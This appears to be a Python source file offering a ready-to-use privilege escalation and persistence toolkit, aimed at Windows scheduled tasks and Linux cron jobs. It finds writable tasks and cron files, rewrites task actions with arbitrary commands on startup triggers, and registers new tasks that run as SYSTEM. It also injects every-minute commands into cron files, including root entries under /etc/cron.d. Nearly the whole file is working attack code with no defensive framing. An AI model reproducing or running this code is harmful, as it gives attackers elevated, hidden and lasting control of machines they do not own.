import subprocess
import os
import tempfile
import time
from typing import Optional, Dict, Any, List

class ScheduledTaskHijacking:
    def __init__(self):
        self.name = "Scheduled Task/Cron Hijacking"
        self.description = "Exploit writable scheduled tasks for privilege escalation"
        self.target_os = "Windows"
        self.exploitable_tasks = []
        
    def enumerate_scheduled_tasks(self) -> Dict[str, Any]:
        """Enumerate all scheduled tasks on system"""
        results = {
            "attack": self.name,
            "status": "pending",
            "details": {}
        }
        
        try:
            ps_script = """
$tasks = @()
Get-ScheduledTask | ForEach-Object {
    $task = $_
    $action = $task.Actions[0]
    
    if ($action) {
        $taskPath = $task.TaskPath
        $taskName = $task.TaskName
        
        try {
            $taskFile = "C:\\Windows\\System32\\tasks" + $taskPath + $taskName
            $acl = Get-Acl $taskFile -ErrorAction SilentlyContinue
            
            foreach ($access in $acl.Access) {
                if ($access.IdentityReference -match "Users" -or $access.IdentityReference -match "Everyone") {
                    if ($access.FileSystemRights -match "Modify|Write|FullControl") {
                        $tasks += @{
                            TaskPath = $taskPath
                            TaskName = $taskName
                            Principal = $task.Principal.UserId
                            Command = $action.Execute
                            Arguments = $action.Arguments
                            Writable = $true
                        }
                    }
                }
            }
        } catch {}
    }
}

$tasks | ConvertTo-Json -Depth 3
"""
            
            result = subprocess.run(
                ['powershell', '-Command', ps_script],
                capture_output=True,
                text=True,
                timeout=30
            )
            
            if result.returncode == 0:
                import json
                try:
                    data = json.loads(result.stdout)
                    self.exploitable_tasks = data if isinstance(data, list) else [data]
                    
                    results["status"] = "successful"
                    results["details"]["total_tasks"] = len(self.exploitable_tasks)
                    results["details"]["exploitable_tasks"] = [
                        {'path': t.get('TaskPath'), 'name': t.get('TaskName')} 
                        for t in self.exploitable_tasks[:5]
                    ]
                except:
                    results["status"] = "partial"
                    
        except Exception as e:
            results["status"] = "failed"
            results["details"]["error"] = str(e)
        
        return results
    
    def hijack_task(self, task_path: str, task_name: str, command: str,
                   trigger_delay: int = 60) -> Dict[str, Any]:
        """Hijack scheduled task with malicious command"""
        results = {
            "target_task": f"{task_path}{task_name}",
            "status": "pending",
            "details": {}
        }
        
        try:
            ps_script = f"""
$taskPath = "{task_path}"
$taskName = "{task_name}"
$command = "{command}"

try {{
    $task = Get-ScheduledTask -TaskPath $taskPath -TaskName $taskName -ErrorAction SilentlyContinue
    
    if ($task) {{
        $action = New-ScheduledTaskAction -Execute $command
        $trigger = New-ScheduledTaskTrigger -AtStartup -RandomDelay (New-TimeSpan -Seconds {trigger_delay})
        
        Set-ScheduledTask -TaskPath $taskPath -TaskName $taskName -Action $action -Trigger $trigger -ErrorAction SilentlyContinue
        
        "SUCCESS"
    }} else {{
        "TASK_NOT_FOUND"
    }}
}} catch {{
    "HIJACK_FAILED"
}}
"""
            
            result = subprocess.run(
                ['powershell', '-Command', ps_script],
                capture_output=True,
                text=True,
                timeout=15
            )
            
            if result.returncode == 0 and "SUCCESS" in result.stdout:
                results["status"] = "successful"
                results["details"]["hijacked"] = True
                results["details"]["command"] = command
                results["details"]["trigger_delay"] = trigger_delay
            else:
                results["status"] = "failed"
                results["details"]["reason"] = result.stdout.strip()
                
        except Exception as e:
            results["status"] = "failed"
            results["details"]["error"] = str(e)
        
        return results
    
    def create_persistence_task(self, task_name: str, command: str,
                               run_as_system: bool = True) -> Dict[str, Any]:
        """Create new scheduled task for persistence"""
        results = {
            "task_name": task_name,
            "status": "pending",
            "details": {}
        }
        
        try:
            ps_script = f"""
$taskName = "{task_name}"
$command = "{command}"
$runAsSystem = {str(run_as_system).lower()}

$action = New-ScheduledTaskAction -Execute $command
$trigger = New-ScheduledTaskTrigger -AtStartup
$principal = if ($runAsSystem) {{ 
    New-ScheduledTaskPrincipal -UserId "SYSTEM" -RunLevel Highest 
}} else {{ 
    New-ScheduledTaskPrincipal -RunLevel Highest 
}}

$task = New-ScheduledTask -Action $action -Trigger $trigger -Principal $principal
Register-ScheduledTask -TaskName $taskName -InputObject $task -Force -ErrorAction SilentlyContinue

"SUCCESS"
"""
            
            result = subprocess.run(
                ['powershell', '-Command', ps_script],
                capture_output=True,
                text=True,
                timeout=15
            )
            
            if result.returncode == 0 and "SUCCESS" in result.stdout:
                results["status"] = "successful"
                results["details"]["created"] = True
                results["details"]["run_as_system"] = run_as_system
            else:
                results["status"] = "failed"
                
        except Exception as e:
            results["status"] = "failed"
            results["details"]["error"] = str(e)
        
        return results
    
    def list_exploitable_tasks(self) -> List[Dict]:
        """Return list of exploitable tasks"""
        return self.exploitable_tasks
    
    def remove_persistence_task(self, task_name: str) -> bool:
        """Remove persistence task"""
        try:
            ps_script = f"""
Unregister-ScheduledTask -TaskName "{task_name}" -Confirm:$false -ErrorAction SilentlyContinue
"SUCCESS"
"""
            
            result = subprocess.run(
                ['powershell', '-Command', ps_script],
                capture_output=True,
                text=True,
                timeout=10
            )
            
            return result.returncode == 0
            
        except:
            return False


class CronJobHijacking:
    def __init__(self):
        self.name = "Cron Job Hijacking"
        self.description = "Exploit writable cron jobs for Linux privilege escalation"
        self.target_os = "Linux"
        self.exploitable_crons = []
        
    def enumerate_cron_jobs(self) -> Dict[str, Any]:
        """Enumerate cron jobs for exploitation"""
        results = {
            "attack": self.name,
            "status": "pending",
            "details": {}
        }
        
        try:
            crontabs = [
                '/var/spool/cron/crontabs/',
                '/var/spool/cron/',
                '/etc/cron.d/',
                '/etc/cron.daily/',
                '/etc/cron.hourly/',
                '/etc/cron.monthly/',
                '/etc/cron.weekly/'
            ]
            
            for cron_dir in crontabs:
                if os.path.exists(cron_dir):
                    try:
                        for file in os.listdir(cron_dir):
                            file_path = os.path.join(cron_dir, file)
                            
                            if os.path.isfile(file_path):
                                try:
                                    stat_info = os.stat(file_path)
                                    mode = stat_info.st_mode
                                    
                                    if mode & 0o222:
                                        with open(file_path, 'r') as f:
                                            content = f.read()
                                        
                                        self.exploitable_crons.append({
                                            'path': file_path,
                                            'writable': True,
                                            'owner': stat_info.st_uid,
                                            'command_count': len(content.split('\n'))
                                        })
                                except:
                                    pass
                    except:
                        pass
            
            if self.exploitable_crons:
                results["status"] = "successful"
                results["details"]["exploitable_crons"] = len(self.exploitable_crons)
                results["details"]["crons"] = [c['path'] for c in self.exploitable_crons[:5]]
            else:
                results["status"] = "failed"
                results["details"]["reason"] = "No writable cron jobs found"
                
        except Exception as e:
            results["status"] = "failed"
            results["details"]["error"] = str(e)
        
        return results
    
    def hijack_cron_job(self, cron_path: str, command: str) -> Dict[str, Any]:
        """Inject command into cron job"""
        results = {
            "target_cron": cron_path,
            "status": "pending",
            "details": {}
        }
        
        try:
            if not os.path.exists(cron_path):
                results["status"] = "failed"
                results["details"]["reason"] = "Cron file not found"
                return results
            
            stat_info = os.stat(cron_path)
            if not (stat_info.st_mode & 0o222):
                results["status"] = "failed"
                results["details"]["reason"] = "Cron file not writable"
                return results
            
            with open(cron_path, 'r') as f:
                content = f.read()
            
            injection = f"\n* * * * * {command}\n"
            
            with open(cron_path, 'a') as f:
                f.write(injection)
            
            results["status"] = "successful"
            results["details"]["injected"] = True
            results["details"]["command"] = command
            
        except Exception as e:
            results["status"] = "failed"
            results["details"]["error"] = str(e)
        
        return results
    
    def create_privileged_cron(self, command: str, run_as_root: bool = True) -> Dict[str, Any]:
        """Create new cron job for persistence"""
        results = {
            "status": "pending",
            "details": {}
        }
        
        try:
            cron_entry = f"* * * * * {command}"
            
            if run_as_root:
                cron_file = "/etc/cron.d/persistence_job"
                cron_entry = f"* * * * * root {command}"
            else:
                result = subprocess.run(['whoami'], capture_output=True, text=True)
                username = result.stdout.strip()
                cron_file = f"/var/spool/cron/crontabs/{username}"
            
            try:
                with open(cron_file, 'a') as f:
                    f.write(cron_entry + '\n')
                
                results["status"] = "successful"
                results["details"]["cron_file"] = cron_file
                results["details"]["command"] = command
                
            except PermissionError:
                temp_cron = tempfile.NamedTemporaryFile(mode='w', delete=False, suffix='.cron')
                temp_cron.write(cron_entry + '\n')
                temp_cron.close()
                
                result = subprocess.run(['crontab', temp_cron.name], capture_output=True)
                os.remove(temp_cron.name)
                
                if result.returncode == 0:
                    results["status"] = "successful"
                    results["details"]["via_crontab"] = True
                else:
                    results["status"] = "failed"
                    results["details"]["reason"] = "crontab command failed"
                    
        except Exception as e:
            results["status"] = "failed"
            results["details"]["error"] = str(e)
        
        return results
    
    def list_exploitable_crons(self) -> List[Dict]:
        """Return list of exploitable cron jobs"""
        return self.exploitable_crons


task_hijacking = ScheduledTaskHijacking()
cron_hijacking = CronJobHijacking()
